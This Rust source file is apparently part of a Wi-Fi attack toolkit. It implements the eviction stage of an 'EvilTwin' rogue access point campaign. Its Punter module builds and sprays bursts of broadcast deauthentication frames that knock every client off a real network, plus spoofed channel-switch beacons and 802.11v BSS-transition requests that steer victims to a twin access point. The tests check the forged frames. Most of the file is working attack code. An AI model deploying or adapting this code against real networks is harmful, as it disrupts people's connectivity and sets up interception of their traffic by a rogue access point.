//! Punter: injects the EvilTwin eviction frames (broadcast deauth, CSA beacon,
//! per-client 802.11v BTM) on a given interface. Inject-only (no RX, no MAC);
//! one burst per [`Punter::punt`] call, the campaign owns the cadence
//! (`campaigns/eviltwin/punter.py`).
//!
//! Typed differences (plan §41.9): the baseline's `asyncio.sleep(FRAME_GAP_SEC)`
//! between burst copies becomes `thread::sleep` (ADR-0002); the interface is the
//! borrowed [`RadioInterface`] TX surface (the campaign hands it the leased card
//! or a [`super::SharedIface`] guard).

use std::thread;
use std::time::Duration;

use wifit3_protocol::btm::{PHY_TYPE_HT, build_btm_request};
use wifit3_protocol::csa::build_csa_beacon;
use wifit3_protocol::deauth::build_deauth;
use wifit3_protocol::mac::BROADCAST_MAC;
use wifit3_wireless::radio::RadioInterface;

/// Frames per technique per burst (the baseline's `BURST_SIZE`).
pub const BURST_SIZE: usize = 16;
/// Gap between burst copies (the baseline's `FRAME_GAP_SEC = 0.002`).
pub const FRAME_GAP: Duration = Duration::from_millis(2);
/// Class-3 frame from a nonassociated STA (the baseline's `_DEAUTH_REASON`).
const DEAUTH_REASON: u16 = 7;

/// One eviction technique the campaign can enable.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, PartialOrd, Ord)]
pub enum PuntMode {
    /// Broadcast deauth kicking every client off the real AP.
    Deauth,
    /// CSA beacon nudging clients to the decoy channel.
    Csa,
    /// Per-client 802.11v BTM steering one client to the twin BSS.
    Btm,
}

impl PuntMode {
    /// The baseline's enum value string.
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Deauth => "deauth",
            Self::Csa => "csa",
            Self::Btm => "btm",
        }
    }
}

/// The three techniques in the baseline's frame-emit order.
pub const ALL_PUNT_MODES: [PuntMode; 3] = [PuntMode::Deauth, PuntMode::Csa, PuntMode::Btm];

/// Builds and bursts the enabled eviction frames. Constructed once per campaign
/// run with the target/twin identity; [`Punter::punt`] sprays one burst of every
/// enabled technique.
pub struct Punter {
    modes: Vec<PuntMode>,
    deauth: Vec<u8>,
    csa: Vec<u8>,
    target_bssid: [u8; 6],
    twin_bssid: [u8; 6],
    twin_channel: i32,
}

impl Punter {
    /// Precompute the broadcast deauth and CSA beacon; `csa_channel` is the decoy
    /// channel the CSA announces and `source_channel` the channel it switches
    /// from (the baseline's constructor kwargs).
    pub fn new(
        modes: impl IntoIterator<Item = PuntMode>,
        real_beacon: &[u8],
        target_bssid: [u8; 6],
        csa_channel: i32,
        twin_bssid: [u8; 6],
        twin_channel: i32,
        source_channel: i32,
    ) -> Result<Self, String> {
        let deauth = build_deauth(
            &BROADCAST_MAC,
            &target_bssid,
            &target_bssid,
            DEAUTH_REASON,
            false,
            [0, 0],
        );
        let csa = build_csa_beacon(real_beacon, csa_channel, source_channel, 0)
            .map_err(|error| error.to_string())?;
        Ok(Self {
            modes: modes.into_iter().collect(),
            deauth,
            csa,
            target_bssid,
            twin_bssid,
            twin_channel,
        })
    }

    /// The frames one burst carries: deauth, then CSA, then one unicast BTM per
    /// client (the baseline's `_frames`).
    fn frames(&self, clients: &[[u8; 6]]) -> Result<Vec<Vec<u8>>, String> {
        let mut frames = Vec::new();
        if self.modes.contains(&PuntMode::Deauth) {
            frames.push(self.deauth.clone());
        }
        if self.modes.contains(&PuntMode::Csa) {
            frames.push(self.csa.clone());
        }
        if self.modes.contains(&PuntMode::Btm) {
            for client in clients {
                let btm = build_btm_request(
                    client,
                    &self.target_bssid,
                    &self.target_bssid,
                    &self.twin_bssid,
                    self.twin_channel,
                    None,
                    1,
                    true,
                    true,
                    0,
                    255,
                    255,
                    PHY_TYPE_HT,
                    [0, 0],
                )
                .map_err(|error| error.to_string())?;
                frames.push(btm);
            }
        }
        Ok(frames)
    }

    /// Spray one burst of every enabled technique on `iface`: each frame is sent
    /// [`BURST_SIZE`] times with [`FRAME_GAP`] between copies.
    pub fn punt(&self, iface: &mut dyn RadioInterface, clients: &[[u8; 6]]) -> Result<(), String> {
        for frame in self.frames(clients).map_err(|error| error.to_string())? {
            for _ in 0..BURST_SIZE {
                iface.send_no_wait(&frame).map_err(|error| format!("punt send failed: {error}"))?;
                thread::sleep(FRAME_GAP);
            }
        }
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io;
    use std::sync::{Arc, Mutex};

    use wifit3_protocol::ie::{ds_param_ie, generic_rsn_ie, rates_ie, ssid_ie};
    use wifit3_protocol::mac::mac_header;
    use wifit3_types::newtypes::Channel;

    #[derive(Default)]
    struct FakeIface(Arc<Mutex<Vec<Vec<u8>>>>);

    impl RadioInterface for FakeIface {
        fn current_channel(&self) -> Channel {
            Channel::new(1)
        }
        fn set_channel(&mut self, _channel: Channel) -> io::Result<()> {
            Ok(())
        }
        fn send_no_wait(&mut self, frame: &[u8]) -> io::Result<()> {
            self.0.lock().unwrap().push(frame.to_vec());
            Ok(())
        }
        fn send_until_ack(&mut self, _frame: &[u8], _max_retries: usize) -> io::Result<bool> {
            Ok(true)
        }
        fn enable_rx_acks(&mut self) -> io::Result<()> {
            Ok(())
        }
        fn disable_rx_acks(&mut self) -> io::Result<()> {
            Ok(())
        }
        fn register_rx_callback(&mut self, _callback: wifit3_wireless::radio::RxCallback) -> u64 {
            0
        }
        fn unregister_rx_callback(&mut self, _id: u64) {}
    }

    fn beacon() -> Vec<u8> {
        let bssid = [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x78];
        let mut out = mac_header([0x80, 0x00], &BROADCAST_MAC, &bssid, &bssid, [0, 0]);
        out.extend_from_slice(&0u64.to_le_bytes()); // TSF
        out.extend_from_slice(&100u16.to_le_bytes()); // beacon interval
        out.extend_from_slice(&0x0411u16.to_le_bytes()); // capability
        out.extend_from_slice(&ssid_ie(b"GL-Test"));
        out.extend_from_slice(&rates_ie(11));
        out.extend_from_slice(&ds_param_ie(11));
        out.extend_from_slice(&generic_rsn_ie());
        out
    }

    fn punter(modes: impl IntoIterator<Item = PuntMode>) -> Punter {
        Punter::new(
            modes,
            &beacon(),
            [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x78],
            1,
            [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x79],
            6,
            11,
        )
        .expect("punter")
    }

    #[test]
    fn punt_frames_by_mode() {
        // mgmt subtype in FC[0]: CSA beacon 0x80, deauth 0xC0, BTM action 0xD0.
        let cases: [(Vec<PuntMode>, Vec<u8>); 4] = [
            (vec![PuntMode::Csa], vec![0x80]),
            (vec![PuntMode::Deauth], vec![0xC0]),
            (vec![PuntMode::Deauth, PuntMode::Csa], vec![0x80, 0xC0]),
            (vec![], vec![]),
        ];
        for (modes, want) in cases {
            let mut iface = FakeIface::default();
            punter(modes).punt(&mut iface, &[[0x02, 0xaa, 0xaa, 0xaa, 0xaa, 0xaa]]).expect("punt");
            let sent = iface.0.lock().unwrap().clone();
            let firsts: Vec<u8> = sent.iter().map(|f| f[0]).collect();
            let uniq: Vec<u8> = {
                let mut u = firsts.clone();
                u.sort();
                u.dedup();
                u
            };
            assert_eq!(uniq, want);
        }
    }

    #[test]
    fn btm_is_unicast_per_client() {
        let mut iface = FakeIface::default();
        let clients = [[0x02, 0xaa, 0xaa, 0xaa, 0xaa, 0xaa], [0x02, 0xbb, 0xbb, 0xbb, 0xbb, 0xbb]];
        punter([PuntMode::Btm]).punt(&mut iface, &clients).expect("punt");
        let sent = iface.0.lock().unwrap().clone();
        assert!(sent.iter().all(|f| f[0] == 0xD0));
        let addr1: Vec<Vec<u8>> = sent.iter().map(|f| f[4..10].to_vec()).collect();
        let mut uniq = addr1.clone();
        uniq.sort();
        uniq.dedup();
        assert_eq!(uniq.len(), 2); // one steer addressed to each client
        assert!(sent.iter().all(|f| f[16..22] == [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x78])); // a3 = target
    }

    #[test]
    fn btm_with_no_clients_sends_nothing() {
        let mut iface = FakeIface::default();
        punter([PuntMode::Btm]).punt(&mut iface, &[]).expect("punt");
        assert!(iface.0.lock().unwrap().is_empty());
    }

    #[test]
    fn csa_channel_is_decoupled() {
        let mut a = FakeIface::default();
        let mut b = FakeIface::default();
        punter([PuntMode::Csa]).punt(&mut a, &[]).expect("punt a");
        Punter::new(
            [PuntMode::Csa],
            &beacon(),
            [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x78],
            6,
            [0x94, 0x83, 0xc4, 0x8c, 0x3f, 0x79],
            6,
            11,
        )
        .expect("punter b")
        .punt(&mut b, &[])
        .expect("punt b");
        let sa = a.0.lock().unwrap()[0].clone();
        let sb = b.0.lock().unwrap()[0].clone();
        assert_ne!(sa, sb); // different CSA target channel -> different beacon bytes
    }
}
